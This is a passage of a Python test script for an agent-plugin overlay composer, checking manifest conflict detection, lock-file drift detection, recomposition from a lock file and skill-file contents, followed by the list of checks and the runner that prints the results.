    if not report.has_structural_conflicts:
        errors.append("expected structural conflict from known_conflicts declaration")
    else:
        types = [c["type"] for c in report.structural_conflicts]
        if "known_conflicts" not in types:
            errors.append(f"expected 'known_conflicts' type, got {types}")

    # Negative case: no known_conflicts should produce no structural conflicts.
    clean = [
        {"name": "overlay-a", "version": "1.0.0", "tags": [],
         "compatibility": {"known_conflicts": []},
         "contributions": {}},
        {"name": "overlay-b", "version": "1.0.0", "tags": [],
         "compatibility": {"known_conflicts": []},
         "contributions": {}},
    ]
    clean_report = detect_conflicts(clean, anchor_map)
    if clean_report.has_structural_conflicts:
        errors.append("clean manifests should not have structural conflicts")

    record(
        'Overlay: known_conflicts declarations produce structural conflicts',
        "known_conflicts declarations produce structural conflicts",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_auxiliary_agent_name_collisions_across_overlays_are_structural_conflicts():
    """Auxiliary agent name collisions across overlays are structural conflicts"""
    from composer import detect_conflicts

    anchor_map = json.loads(read_file(os.path.join(PLUGIN_DIR, "schemas", "anchor-map.json")))
    errors = []

    manifests = [
        {"name": "overlay-a", "version": "1.0.0", "tags": [],
         "compatibility": {},
         "contributions": {
             "auxiliary_agents": [
                 {"name": "shared-scout", "role": "scout", "pipeline": False,
                  "delegation_policy": "orchestrator_optional", "agent_file": "agents/scout.md"}
             ]
         }},
        {"name": "overlay-b", "version": "1.0.0", "tags": [],
         "compatibility": {},
         "contributions": {
             "auxiliary_agents": [
                 {"name": "shared-scout", "role": "scout", "pipeline": False,
                  "delegation_policy": "orchestrator_optional", "agent_file": "agents/scout.md"}
             ]
         }},
    ]
    report = detect_conflicts(manifests, anchor_map)
    if not report.has_structural_conflicts:
        errors.append("expected structural conflict from auxiliary agent name collision")
    else:
        types = [c["type"] for c in report.structural_conflicts]
        if "auxiliary_agent_collision" not in types:
            errors.append(f"expected 'auxiliary_agent_collision' type, got {types}")

    record(
        'Overlay: Auxiliary agent name collisions across overlays are structural conflicts',
        "Auxiliary agent name collisions are structural conflicts",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_after_declaration_cycles_produce_structural_conflicts():
    """After-declaration cycles produce structural conflicts"""
    from composer import detect_conflicts

    anchor_map = json.loads(read_file(os.path.join(PLUGIN_DIR, "schemas", "anchor-map.json")))
    errors = []

    manifests = [
        {"name": "overlay-a", "version": "1.0.0", "tags": [],
         "compatibility": {},
         "contributions": {
             "orchestrator": {
                 "principles": [
                     {"id": "principle-a", "content_file": "a.md", "after": "principle-b"},
                 ]
             }
         }},
        {"name": "overlay-b", "version": "1.0.0", "tags": [],
         "compatibility": {},
         "contributions": {
             "orchestrator": {
                 "principles": [
                     {"id": "principle-b", "content_file": "b.md", "after": "principle-a"},
                 ]
             }
         }},
    ]
    report = detect_conflicts(manifests, anchor_map)
    if not report.has_structural_conflicts:
        errors.append("expected structural conflict from after-declaration cycle")
    else:
        types = [c["type"] for c in report.structural_conflicts]
        if "ordering_cycle" not in types:
            errors.append(f"expected 'ordering_cycle' type, got {types}")

    record(
        'Overlay: After-declaration cycles produce structural conflicts',
        "After-declaration cycles produce structural conflicts",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_deterministic_additive_ordering_across_overlays():
    """Deterministic additive ordering across overlays"""
    from composer import detect_conflicts

    anchor_map = json.loads(read_file(os.path.join(PLUGIN_DIR, "schemas", "anchor-map.json")))
    errors = []

    manifests = [
        {"name": "overlay-b", "version": "1.0.0", "tags": [],
         "compatibility": {},
         "contributions": {
             "orchestrator": {
                 "principles": [
                     {"id": "principle-b", "content_file": "b.md", "after": None},
                 ]
             }
         }},
        {"name": "overlay-a", "version": "1.0.0", "tags": [],
         "compatibility": {},
         "contributions": {
             "orchestrator": {
                 "principles": [
                     {"id": "principle-a", "content_file": "a.md", "after": None},
                 ]
             }
         }},
    ]
    report = detect_conflicts(manifests, anchor_map)
    if report.has_structural_conflicts:
        errors.append(f"unexpected structural conflicts: {report.structural_conflicts}")

    if not report.additive_overlaps:
        errors.append("expected additive overlap for orchestrator.principles")
    else:
        overlap = report.additive_overlaps[0]
        order = overlap.get("order", [])
        ids = [entry.get("id") for _, entry in order]
        if ids != ["principle-a", "principle-b"]:
            errors.append(
                f"expected lexicographic ordering [principle-a, principle-b], got {ids}"
            )

    # Verify determinism: same input reversed should yield same order.
    reversed_manifests = list(reversed(manifests))
    report2 = detect_conflicts(reversed_manifests, anchor_map)
    if report2.additive_overlaps:
        order2 = report2.additive_overlaps[0].get("order", [])
        ids2 = [entry.get("id") for _, entry in order2]
        if ids != ids2:
            errors.append(
                f"ordering not deterministic: {ids} vs {ids2}"
            )

    record(
        'Overlay: Deterministic additive ordering across overlays',
        "Deterministic additive ordering across overlays",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_semantic_tension_warnings_for_high_leverage_surfaces():
    """Semantic tension warnings for high-leverage surfaces"""
    from composer import detect_conflicts

    anchor_map = json.loads(read_file(os.path.join(PLUGIN_DIR, "schemas", "anchor-map.json")))
    errors = []

    # Two overlays contributing to orchestrator.principles (high-leverage surface).
    manifests = [
        {"name": "overlay-a", "version": "1.0.0", "tags": [],
         "compatibility": {},
         "contributions": {
             "orchestrator": {
                 "principles": [
                     {"id": "principle-a", "content_file": "a.md", "after": None},
                 ]
             }
         }},
        {"name": "overlay-b", "version": "1.0.0", "tags": [],
         "compatibility": {},
         "contributions": {
             "orchestrator": {
                 "principles": [
                     {"id": "principle-b", "content_file": "b.md", "after": None},
                 ]
             }
         }},
    ]
    report = detect_conflicts(manifests, anchor_map)
    hl_tensions = [t for t in report.semantic_tensions if t["type"] == "high_leverage_surface"]
    if not hl_tensions:
        errors.append("expected high_leverage_surface semantic tension for orchestrator.principles")

    # Two overlays contributing to a high-leverage anchor (safety_rules).
    anchor_manifests = [
        {"name": "overlay-a", "version": "1.0.0", "tags": [],
         "compatibility": {},
         "contributions": {
             "agents": {
                 "executor": {
                     "prompt_sections": {
                         "safety_rules": [
                             {"id": "safety-a", "content_file": "a.md", "after": None},
                         ]
                     }
                 }
             }
         }},
        {"name": "overlay-b", "version": "1.0.0", "tags": [],
         "compatibility": {},
         "contributions": {
             "agents": {
                 "executor": {
                     "prompt_sections": {
                         "safety_rules": [
                             {"id": "safety-b", "content_file": "b.md", "after": None},
                         ]
                     }
                 }
             }
         }},
    ]
    report2 = detect_conflicts(anchor_manifests, anchor_map)
    hl_tensions2 = [t for t in report2.semantic_tensions if t["type"] == "high_leverage_surface"]
    if not hl_tensions2:
        errors.append("expected high_leverage_surface semantic tension for executor.safety_rules")

    record(
        'Overlay: Semantic tension warnings for high-leverage surfaces',
        "Semantic tension warnings for high-leverage surfaces",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_semantic_tension_warnings_for_shared_review_tags():
    """Semantic tension warnings for shared review tags"""
    from composer import detect_conflicts

    anchor_map = json.loads(read_file(os.path.join(PLUGIN_DIR, "schemas", "anchor-map.json")))
    errors = []

    manifests = [
        {"name": "overlay-a", "version": "1.0.0", "tags": ["compute"],
         "compatibility": {"review_when_combined_with_tags": ["compute"]},
         "contributions": {}},
        {"name": "overlay-b", "version": "1.0.0", "tags": ["compute"],
         "compatibility": {},
         "contributions": {}},
    ]
    report = detect_conflicts(manifests, anchor_map)
    tag_tensions = [t for t in report.semantic_tensions if t["type"] == "shared_review_tag"]
    if not tag_tensions:
        errors.append("expected shared_review_tag semantic tension")
    else:
        if tag_tensions[0].get("tag") != "compute":
            errors.append(f"expected tag 'compute', got {tag_tensions[0].get('tag')}")

    # Negative: non-matching tags should produce no tension.
    clean_manifests = [
        {"name": "overlay-a", "version": "1.0.0", "tags": ["compute"],
         "compatibility": {"review_when_combined_with_tags": ["storage"]},
         "contributions": {}},
        {"name": "overlay-b", "version": "1.0.0", "tags": ["compute"],
         "compatibility": {},
         "contributions": {}},
    ]
    clean_report = detect_conflicts(clean_manifests, anchor_map)
    clean_tag_tensions = [t for t in clean_report.semantic_tensions if t["type"] == "shared_review_tag"]
    if clean_tag_tensions:
        errors.append("non-matching review tags should not produce tension")

    record(
        'Overlay: Semantic tension warnings for shared review tags',
        "Semantic tension warnings for shared review tags",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


# Doctor / drift-check evals

def _compose_fixture_overlay(tmp_dir):
    """Helper: compose the test-overlay fixture into a temp project dir."""
    from composer import compose, _write_outputs

    project_path = os.path.join(tmp_dir, "project")
    os.makedirs(os.path.join(project_path, "spec"), exist_ok=True)

    plugin_root = str(REPO_ROOT / PLUGIN_DIR)
    overlay_path = str(FIXTURES_DIR / "test-overlay")

    result = compose(plugin_root, [overlay_path], project_path, dry_run=False)
    assert not result["errors"], f"Fixture composition failed: {result['errors']}"

    _write_outputs(
        project_path,
        result["composed_orchestrator"],
        result["lock"],
        result["auxiliary_agents"],
        pending_content_copies=result.get("pending_content_copies", []),
        overlay_info_for_lock=result.get("overlay_info_for_lock", []),
        valid_anchors_by_agent=result.get("valid_anchors_by_agent"),
    )

    lock_path = os.path.join(project_path, "spec", "overlay-manifest.lock")
    with open(lock_path, "r", encoding="utf-8") as fh:
        lock_data = json.load(fh)

    return project_path, overlay_path, lock_data


def check_drift_check_returns_current_for_freshly_composed_project():
    """drift_check returns 'current' for freshly composed project"""
    from composer import drift_check

    errors = []
    tmp_dir = tempfile.mkdtemp(prefix="eval_ovl013_")
    try:
        project_path, overlay_path, lock_data = _compose_fixture_overlay(tmp_dir)
        plugin_root = str(REPO_ROOT / PLUGIN_DIR)

        result = drift_check(plugin_root, project_path)
        if result["status"] != "current":
            errors.append(f"expected status 'current', got {result['status']!r}")
        if not result["orchestrator_composed"]:
            errors.append("expected orchestrator_composed=True")
        if not result["overlays"]:
            errors.append("expected at least one overlay status")
        elif not result["overlays"][0]["source_exists"]:
            errors.append("expected source_exists=True")
        elif not result["overlays"][0]["manifest_match"]:
            errors.append("expected manifest_match=True")
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

    record(
        "Overlay: drift_check returns 'current' for freshly composed project",
        "drift_check returns 'current' for freshly composed project",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_drift_check_detects_stale_base_version():
    """drift_check detects stale base version"""
    from composer import drift_check

    errors = []
    tmp_dir = tempfile.mkdtemp(prefix="eval_ovl014_")
    try:
        project_path, overlay_path, lock_data = _compose_fixture_overlay(tmp_dir)
        plugin_root = str(REPO_ROOT / PLUGIN_DIR)

        # Mutate the lock to simulate a version mismatch.
        lock_path = os.path.join(project_path, "spec", "overlay-manifest.lock")
        lock_data["system2_version"] = "0.0.0-fake"
        with open(lock_path, "w", encoding="utf-8") as fh:
            json.dump(lock_data, fh, indent=2)

        result = drift_check(plugin_root, project_path)
        if result["status"] != "stale_base":
            errors.append(f"expected status 'stale_base', got {result['status']!r}")
        stale_msgs = [d for d in result["details"] if d["type"] == "stale_base"]
        if not stale_msgs:
            errors.append("expected a stale_base detail entry")
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

    record(
        'Overlay: drift_check detects stale base version',
        "drift_check detects stale base version",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_drift_check_detects_stale_overlay_manifest():
    """drift_check detects stale overlay manifest"""
    from composer import drift_check

    errors = []
    tmp_dir = tempfile.mkdtemp(prefix="eval_ovl015_")
    try:
        project_path, overlay_path, lock_data = _compose_fixture_overlay(tmp_dir)
        plugin_root = str(REPO_ROOT / PLUGIN_DIR)

        # Mutate the lock's manifest_hash to simulate manifest drift.
        lock_path = os.path.join(project_path, "spec", "overlay-manifest.lock")
        lock_data["overlays"][0]["manifest_hash"] = "sha256:0000000000000000000000000000000000000000000000000000000000000000"
        with open(lock_path, "w", encoding="utf-8") as fh:
            json.dump(lock_data, fh, indent=2)

        result = drift_check(plugin_root, project_path)
        if result["status"] != "stale_overlay":
            errors.append(f"expected status 'stale_overlay', got {result['status']!r}")
        stale_msgs = [d for d in result["details"] if d["type"] == "stale_manifest"]
        if not stale_msgs:
            errors.append("expected a stale_manifest detail entry")
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

    record(
        'Overlay: drift_check detects stale overlay manifest',
        "drift_check detects stale overlay manifest",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_drift_check_detects_stale_overlay_content():
    """drift_check detects stale overlay content"""
    from composer import drift_check

    errors = []
    tmp_dir = tempfile.mkdtemp(prefix="eval_ovl016_")
    try:
        project_path, overlay_path, lock_data = _compose_fixture_overlay(tmp_dir)
        plugin_root = str(REPO_ROOT / PLUGIN_DIR)

        # Mutate the lock's content_hash to simulate content drift.
        lock_path = os.path.join(project_path, "spec", "overlay-manifest.lock")
        lock_data["overlays"][0]["content_hash"] = "sha256:0000000000000000000000000000000000000000000000000000000000000000"
        with open(lock_path, "w", encoding="utf-8") as fh:
            json.dump(lock_data, fh, indent=2)

        result = drift_check(plugin_root, project_path)
        if result["status"] != "stale_overlay":
            errors.append(f"expected status 'stale_overlay', got {result['status']!r}")
        stale_msgs = [d for d in result["details"] if d["type"] == "stale_content"]
        if not stale_msgs:
            errors.append("expected a stale_content detail entry")
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

    record(
        'Overlay: drift_check detects stale overlay content',
        "drift_check detects stale overlay content",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_drift_check_detects_missing_overlay_source_path():
    """drift_check detects missing overlay source path"""
    from composer import drift_check

    errors = []
    tmp_dir = tempfile.mkdtemp(prefix="eval_ovl017_")
    try:
        project_path, overlay_path, lock_data = _compose_fixture_overlay(tmp_dir)
        plugin_root = str(REPO_ROOT / PLUGIN_DIR)

        # Point the lock at a non-existent source path.
        lock_path = os.path.join(project_path, "spec", "overlay-manifest.lock")
        lock_data["overlays"][0]["source_path"] = "/nonexistent/path/to/overlay"
        with open(lock_path, "w", encoding="utf-8") as fh:
            json.dump(lock_data, fh, indent=2)

        result = drift_check(plugin_root, project_path)
        if result["status"] != "broken":
            errors.append(f"expected status 'broken', got {result['status']!r}")
        missing_msgs = [d for d in result["details"] if d["type"] == "missing_source"]
        if not missing_msgs:
            errors.append("expected a missing_source detail entry")
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

    record(
        'Overlay: drift_check detects missing overlay source path',
        "drift_check detects missing overlay source path",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_drift_check_detects_missing_project_local_overlay_copy():
    """drift_check detects missing project-local overlay copy"""
    from composer import drift_check

    errors = []
    tmp_dir = tempfile.mkdtemp(prefix="eval_ovl018_")
    try:
        project_path, overlay_path, lock_data = _compose_fixture_overlay(tmp_dir)
        plugin_root = str(REPO_ROOT / PLUGIN_DIR)

        # Remove the project-local overlay copy.
        local_dir = os.path.join(project_path, ".system2", "overlays", "test-overlay")
        if os.path.isdir(local_dir):
            shutil.rmtree(local_dir)

        result = drift_check(plugin_root, project_path)
        if result["status"] != "broken":
            errors.append(f"expected status 'broken', got {result['status']!r}")
        missing_msgs = [d for d in result["details"] if d["type"] == "missing_local"]
        if not missing_msgs:
            errors.append("expected a missing_local detail entry")
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

    record(
        'Overlay: drift_check detects missing project-local overlay copy',
        "drift_check detects missing project-local overlay copy",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_from_lock_recomposes_using_locked_overlay_paths():
    """--from-lock recomposes using locked overlay paths"""
    errors = []
    tmp_dir = tempfile.mkdtemp(prefix="eval_ovl019_")
    try:
        project_path, overlay_path, lock_data = _compose_fixture_overlay(tmp_dir)
        plugin_root = str(REPO_ROOT / PLUGIN_DIR)

        # Verify lock file has source_path entries.
        lock_path = os.path.join(project_path, "spec", "overlay-manifest.lock")
        with open(lock_path, "r", encoding="utf-8") as fh:
            lock = json.load(fh)
        source_paths = [ov["source_path"] for ov in lock.get("overlays", [])]
        if not source_paths:
            errors.append("lock file has no overlay source paths")
        else:
            # Remove composed orchestrator to verify recomposition writes it without creating CLAUDE.md.
            orchestrator_path = os.path.join(project_path, ".system2", "claude-code", "orchestrator.md")
            if os.path.isfile(orchestrator_path):
                os.unlink(orchestrator_path)

            # Run composer with --from-lock.
            cmd = [
                sys.executable, str(REPO_ROOT / PLUGIN_DIR / "scripts" / "composer.py"),
                "--base", plugin_root,
                "--project", project_path,
                "--from-lock",
                "--format", "json",
            ]
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
            if proc.returncode != 0:
                errors.append(f"--from-lock exited with code {proc.returncode}: {proc.stderr}")
            elif os.path.exists(os.path.join(project_path, "CLAUDE.md")):
                errors.append("--from-lock unexpectedly created CLAUDE.md")
            elif not os.path.isfile(orchestrator_path):
                errors.append("--from-lock did not write .system2/claude-code/orchestrator.md")
            else:
                with open(orchestrator_path, "r", encoding="utf-8") as fh:
                    first_line = fh.readline()
                if not first_line.startswith("<!-- COMPOSED:"):
                    errors.append("recomposed orchestrator missing COMPOSED header")
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

    record(
        'Overlay: --from-lock recomposes using locked overlay paths',
        "--from-lock recomposes using locked overlay paths",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_drift_check_returns_no_lock_when_lock_file_is_absent():
    """drift_check returns 'no_lock' when lock file is absent"""
    from composer import drift_check

    errors = []
    tmp_dir = tempfile.mkdtemp(prefix="eval_ovl020_")
    try:
        project_path = os.path.join(tmp_dir, "empty-project")
        os.makedirs(project_path)
        plugin_root = str(REPO_ROOT / PLUGIN_DIR)

        result = drift_check(plugin_root, project_path)
        if result["status"] != "no_lock":
            errors.append(f"expected status 'no_lock', got {result['status']!r}")
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

    record(
        "Overlay: drift_check returns 'no_lock' when lock file is absent",
        "drift_check returns 'no_lock' when lock file is absent",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_default_profile_entry_commands():
    """Check shipped instructions, independently of the argv used by compiler tests."""
    errors = []
    composer = 'python3 -ISB "${CLAUDE_PLUGIN_ROOT}/scripts/composer.py" --base "${CLAUDE_PLUGIN_ROOT}" --project .'
    runner = 'python3 -ISB "$SYSTEM2_COMPILER"'
    for target, path in (
        ("claude-code", "plugin/skills/{}/SKILL.md"),
        ("codex", "distributions/codex/skills/{}/SKILL.md"),
        ("pi", "distributions/pi/prompts/{}.md"),
    ):
        claude = target == "claude-code"
        entry = read_file(path.format("run" if claude else "system2")).partition("## Operating principles")[0]
        compose, profile, doctor = (
            read_file(path.format(name if claude else "system2-" + name))
            for name in ("compose", "profile", "doctor")
        )
        start = composer if claude else runner + " compile"
        if start + " --workflow --format json" not in entry.splitlines():
            errors.append(f"{target}: missing fixed workflow command before bootstrap")
        if "--workflow --pin TOKEN --format json" not in entry or "--role NAME" not in entry:
            errors.append(f"{target}: missing pinned reuse or role lookup")
        if "--workflow" in compose + profile + doctor or "--apply-reviewed" in profile + doctor:
            errors.append(f"{target}: workflow or apply flags in the wrong utility")
        status = 'python3 -ISB "${CLAUDE_PLUGIN_ROOT}/scripts/default_status.py"' if claude else runner + " profile default"
        predict = composer + " --doctor" if claude else runner + " doctor"
        if status + " --format json" not in profile or predict + " --default --format json" not in doctor:
            errors.append(f"{target}: missing read-only default inspection or prediction command")
        preview = compose.partition("--review --dry-run --format json")[2]
        consent, apply, payload = preview.partition("--apply-reviewed --format json")
        if not (apply and "confirmation" in consent and "separate explicit acknowledgment" in consent
                and "{review_id,approval_ref,warning_ack_ref?}" in payload):
            errors.append(f"{target}: expected review, distinct consents, then referenced apply")

    record("Overlay: default profile entry commands", "Workflow, inspection and reviewed changes stay separate",
           not errors, "; ".join(errors))


def check_doctor_skill_file_exists_with_correct_frontmatter():
    """doctor skill file exists with correct frontmatter"""
    path = f"{PLUGIN_DIR}/skills/doctor/SKILL.md"
    errors = []
    if not file_exists(path):
        errors.append(f"{path} does not exist")
    else:
        content = read_file(path)
        fm = extract_frontmatter(content)
        if fm is None:
            errors.append("SKILL.md has no YAML frontmatter")
        else:
            if "name: doctor" not in fm:
                errors.append("frontmatter missing 'name: doctor'")
            if "description:" not in fm:
                errors.append("frontmatter missing description")
        if "--doctor" not in content:
            errors.append("SKILL.md does not reference --doctor flag")
        if "read-only" not in content.lower() and "read only" not in content.lower():
            errors.append("SKILL.md should describe the command as read-only")

    record(
        'Overlay: doctor skill file exists with correct frontmatter',
        "doctor skill file exists with correct frontmatter",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_drift_check_detects_mutated_project_local_overlay_copy():
    """drift_check detects mutated project-local overlay copy"""
    from composer import drift_check

    errors = []
    tmp_dir = tempfile.mkdtemp(prefix="eval_ovl022_")
    try:
        project_path, overlay_path, lock_data = _compose_fixture_overlay(tmp_dir)
        plugin_root = str(REPO_ROOT / PLUGIN_DIR)

        # Mutate a file in the project-local overlay copy.
        local_principles = os.path.join(
            project_path, ".system2", "overlays", "test-overlay",
            "contributions", "orchestrator", "principles.md",
        )
        if not os.path.isfile(local_principles):
            errors.append(f"local principles file not found at {local_principles}")
        else:
            with open(local_principles, "a", encoding="utf-8") as fh:
                fh.write("\n<!-- injected mutation -->")

            result = drift_check(plugin_root, project_path)
            if result["status"] != "stale_overlay":
                errors.append(f"expected status 'stale_overlay', got {result['status']!r}")
            stale_msgs = [d for d in result["details"] if d["type"] == "stale_local"]
            if not stale_msgs:
                errors.append("expected a stale_local detail entry")
            ov_statuses = [o for o in result["overlays"] if o["name"] == "test-overlay"]
            if ov_statuses and ov_statuses[0].get("local_match") is not False:
                errors.append("expected local_match=False on overlay status")
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

    record(
        'Overlay: drift_check detects mutated project-local overlay copy',
        "drift_check detects mutated project-local overlay copy",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


# Main

ALL_EVALS = [
    # Path migration
    check_claude_project_dir_occurrences_in_agents,
    check_claude_hooks_or_claude_allowlists_paths_in_agents,
    check_hook_commands_use_claude_plugin_root_hooks,
    check_allowlist_args_use_claude_plugin_root_allowlists,
    check_hook_command_quoting_follows_expected_pattern,
    # File inventory
    check_exactly_13_named_agent_md_files_in_agents,
    check_md_files_in_claude_agents,
    check_hook_file_counts_in_hooks,
    check_allowlist_file_count_in_allowlists,
    check_monitor_hooks,
    # Manifests
    check_plugin_json_valid_json_with_correct_fields,
    check_marketplace_json_valid_json_with_correct_fields,
    check_version_file_matches_plugin_json_version,
    check_skill_directory_inventory_exact_set_per_skill_skill_md_sanity,
    # Template
    check_skills_init_skill_md_template_content_matches_claude_md,
    check_no_claude_agents_path_in_claude_md_or_template,
    check_template_contains_all_required_section_headings,
    # Orchestrator consistency
    check_delegation_map_names_match_agent_filenames,
    check_agent_frontmatter_name_field_matches_filename,
    check_agent_allowlist_bindings_match_design_spec,
    # Cleanup
    check_deleted_infrastructure_files_do_not_exist,
    check_no_system2_entries_in_gitignore,
    check_spec_pattern_in_gitignore,
    # Documentation
    check_documentation_set_has_required_patterns_no_prohibited_patterns,
    check_no_requirement_ids_in_implementation_files,
    # Security
    check_no_non_stdlib_imports_in_hook_scripts,
    check_no_network_calls_in_hook_scripts,
    check_safety_instruction_present_in_claude_md_and_template,
    check_allowlist_regex_files_contain_valid_regex,
    check_standalone_stock_role_paths,
    check_standalone_workspace_prefix_equivalence,
    check_standalone_stock_role_protection_views,
    check_standalone_role_lease_decisions,
    check_overlay_hook_security_catches_process_execution_and_dynamic_imports,
    check_rollback_cleans_up_parent_directories_created_by_composition,
    # Maintenance
    check_diff_size_growth_ratio_within_threshold,
    check_interface_churn_within_threshold,
    check_test_preservation_rate_above_threshold,
    # Overlay
    check_overlay_schema_json_exists_valid_json_and_covers_all_contribution_types,
    check_anchor_map_json_has_13_agents_22_anchors_all_after_section_headings_exist_in_agent,
    check_composer_py_exists_and_is_syntactically_valid_python,
    check_composition_with_test_fixture_succeeds_in_dry_run_mode,
    check_composed_claude_md_preserves_base_content_and_includes_overlay_content,
    # Unknown-anchor behavior
    check_skipped_unknown_anchor_contributions_do_not_block_composition,
    # Overlay: conflict detection
    check_known_conflicts_declarations_produce_structural_conflicts,
    check_auxiliary_agent_name_collisions_across_overlays_are_structural_conflicts,
    check_after_declaration_cycles_produce_structural_conflicts,
    check_deterministic_additive_ordering_across_overlays,
    check_semantic_tension_warnings_for_high_leverage_surfaces,
    check_semantic_tension_warnings_for_shared_review_tags,
    # Overlay: doctor / drift-check
    check_drift_check_returns_current_for_freshly_composed_project,
    check_drift_check_detects_stale_base_version,
    check_drift_check_detects_stale_overlay_manifest,
    check_drift_check_detects_stale_overlay_content,
    check_drift_check_detects_missing_overlay_source_path,
    check_drift_check_detects_missing_project_local_overlay_copy,
    check_from_lock_recomposes_using_locked_overlay_paths,
    check_drift_check_returns_no_lock_when_lock_file_is_absent,
    check_doctor_skill_file_exists_with_correct_frontmatter,
    check_default_profile_entry_commands,
    check_drift_check_detects_mutated_project_local_overlay_copy,
]


def main():
    start = time.time()

    print("=" * 70)
    print("System2 Eval Suite")
    print(f"Repo root: {REPO_ROOT}")
    print(f"Goldens:   {GOLDENS_DIR}")
    print("=" * 70)
    print()

    for eval_fn in ALL_EVALS:
        try:
            eval_fn()
        except Exception as e:
            record(
                eval_fn.__doc__.split(":")[0] if eval_fn.__doc__ else eval_fn.__name__,
                f"EXCEPTION in {eval_fn.__name__}",
                False,
                str(e),
            )

    elapsed = time.time() - start

    # Group results by category
    categories = (
        "Path Migration",
        "File Inventory",
        "Manifests",
        "Template Consistency",
        "Orchestrator Consistency",
        "Cleanup",
        "Documentation",
        "Security",
        "Maintenance",
        "Overlay",
    )

    passed = sum(1 for r in results if r.passed)
    failed = sum(1 for r in results if not r.passed)

    for category in categories:
        group = [r for r in results if r.check_name.startswith(category + ":")]
        if group:
            print(f"--- {category} ---")
            for r in group:
                print(r)
            print()

    # Ungrouped (if any)
    grouped_names = {
        r.check_name
        for r in results
        if any(r.check_name.startswith(category + ":") for category in categories)
    }
    ungrouped = [r for r in results if r.check_name not in grouped_names]
    if ungrouped:
        print("--- Other ---")
        for r in ungrouped:
            print(r)
        print()

    print("=" * 70)
    print(f"Results: {passed} passed, {failed} failed, {len(results)} total")
    print(f"Elapsed: {elapsed:.2f}s")
    print("=" * 70)

    sys.exit(0 if failed == 0 else 1)


if __name__ == "__main__":
    main()
